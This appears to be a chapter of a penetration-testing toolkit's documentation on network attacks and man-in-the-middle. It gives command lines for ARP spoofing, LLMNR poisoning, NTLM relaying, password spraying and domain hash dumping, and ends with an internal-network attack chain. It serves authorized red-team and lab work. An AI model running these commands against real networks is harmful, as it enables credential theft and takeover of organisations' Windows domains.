# 11. Network Attacks & MITM

Capture traffic, poison name resolution, relay hashes, own the segment.
Installed by `install.sh` category `networkattack` (Wireshark/tcpdump also covered here).

## Core tools

### Wireshark / tshark `[CORE]`
The packet-analysis standard. GUI (Wireshark) and CLI (tshark).

```bash
wireshark                                    # GUI
tshark -i eth0 -f "port 445" -w capture.pcap
tshark -r capture.pcap -Y "http.request" -T fields -e http.host -e http.request.uri
tshark -r capture.pcap -Y "dns" -T fields -e dns.qry.name | sort -u
```
*Install:* apt `wireshark tshark`.

### tcpdump `[CORE]`
CLI capture that exists everywhere.

```bash
tcpdump -i eth0 -nn port 80 -A
tcpdump -i any -w cap.pcap host 10.10.10.10
tcpdump -r cap.pcap 'tcp[tcpflags] & (tcp-syn) != 0'
```
*Install:* apt `tcpdump` (base).

### bettercap `[CORE]`
Swiss-army MITM framework: ARP/DNS spoofing, sniffing, credential harvesting, HTTP hijacking, WiFi attacks — with a web UI.

```bash
bettercap -iface eth0
> net.probe on
> arp.spoof on
> net.sniff on
> set net.sniff.regexp '.*password.*'
bettercap -eval "arp.spoof on; net.sniff on"      # one-liner
bettercap -iface wlan0                              # wifi: wifi.recon, wifi.deauth
```
*Install:* apt `bettercap`.

### Responder `[CORE]`
LLMNR/NBT-NS/mDNS poisoner. In a Windows network, just run it and wait: machines asking for `\\fileserver` get answered by you, and their NTLM hashes arrive.

```bash
sudo responder -I eth0                 # passive/active poisoning
sudo responder -I eth0 -wF             # wpad + force NTLMv2
# hashes land in /usr/share/responder/logs/ → crack with hashcat -m 5600
```
*Install:* apt `responder`.

### mitm6 `[CORE]`
IPv6 DNS takeover: Windows asks for IPv6 DNS, you answer, and route traffic through your relay. Devastating with ntlmrelayx.

```bash
sudo mitm6 -d corp.local
# in parallel:
sudo ntlmrelayx.py -6 -t ldaps://dc.corp.local -wh fakewpad.corp.local -l loot
```
*Install:* apt `mitm6`.

### Impacket suite `[CORE]`
Python implementations of Windows protocols — the AD attack toolbox:

| Script | Purpose |
|---|---|
| `ntlmrelayx.py` | Relay captured NTLM auth to SMB/LDAP/MSSQL |
| `secretsdump.py` | Dump SAM/NTDS hashes (`secretsdump.py corp/admin@dc`) |
| `psexec.py` / `wmiexec.py` / `smbexec.py` / `atexec.py` | Remote command execution |
| `GetNPUsers.py` | AS-REP roasting |
| `GetUserSPNs.py` | Kerberoasting |
| `GetADUsers.py` / `lookupsid.py` | User/SID enumeration |
| `mssqlclient.py` / `smbclient.py` | Interactive protocol clients |
| `ticketer.py` | Golden/silver ticket crafting |

```bash
secretsdump.py -just-dc corp.local/admin@10.0.0.5
GetUserSPNs.py corp.local/user:pass -dc-ip 10.0.0.5 -request
ntlmrelayx.py -t ldap://dc.corp.local --dump-adcs
```
*Install:* apt `python3-impacket` where available + pipx `impacket` (full console scripts).

### CrackMapExec / NetExec `[CORE]`
Automates Impacket-style attacks across whole subnets: SMB/WinRM/LDAP/MSSQL spraying, share enumeration, command execution.

```bash
nxc smb 10.0.0.0/24 -u users.txt -p 'Password1' --continue-on-success
nxc smb targets.txt -u admin -H hashes.txt -x whoami
nxc ldap dc-ip -u user -p pass --users --groups
nxc winrm 10.0.0.5 -u admin -p pass     # evil-winrm-style access
```
*Install:* pipx `netexec` (successor of CrackMapExec).

## Situational / niche

| Tool | Purpose | Notes |
|---|---|---|
| **ettercap** | Classic MITM/GUI | predecessor of bettercap |
| **scapy** | Python packet crafting | `send(IP(dst="1.2.3.4")/ICMP())` |
| **Rogue-MySQL-Server** | Steal NTLM hashes / files via fake MySQL | clone |
| **evilginx2** | Reverse-proxy phishing with session-token capture | red-team only; clones real login pages, captures cookies (bypasses many MFA flows) |
| **dnschef** | Configurable fake DNS server | pairs with MITM setups |
| **stunnel / socat** | TLS wrapping & forwarding | pivoting helpers |

## Classic internal-network chain

```bash
sudo responder -I eth0                          # 1. capture hashes
sudo ntlmrelayx.py -t ldap://dc -wh wpad --dump-adcs   # 2. or relay them
crackmapexec smb 10.0.0.0/24 -u admin -H cracked.txt   # 3. test creds everywhere
secretsdump.py corp/admin@dc-ip                 # 4. dump the domain
```
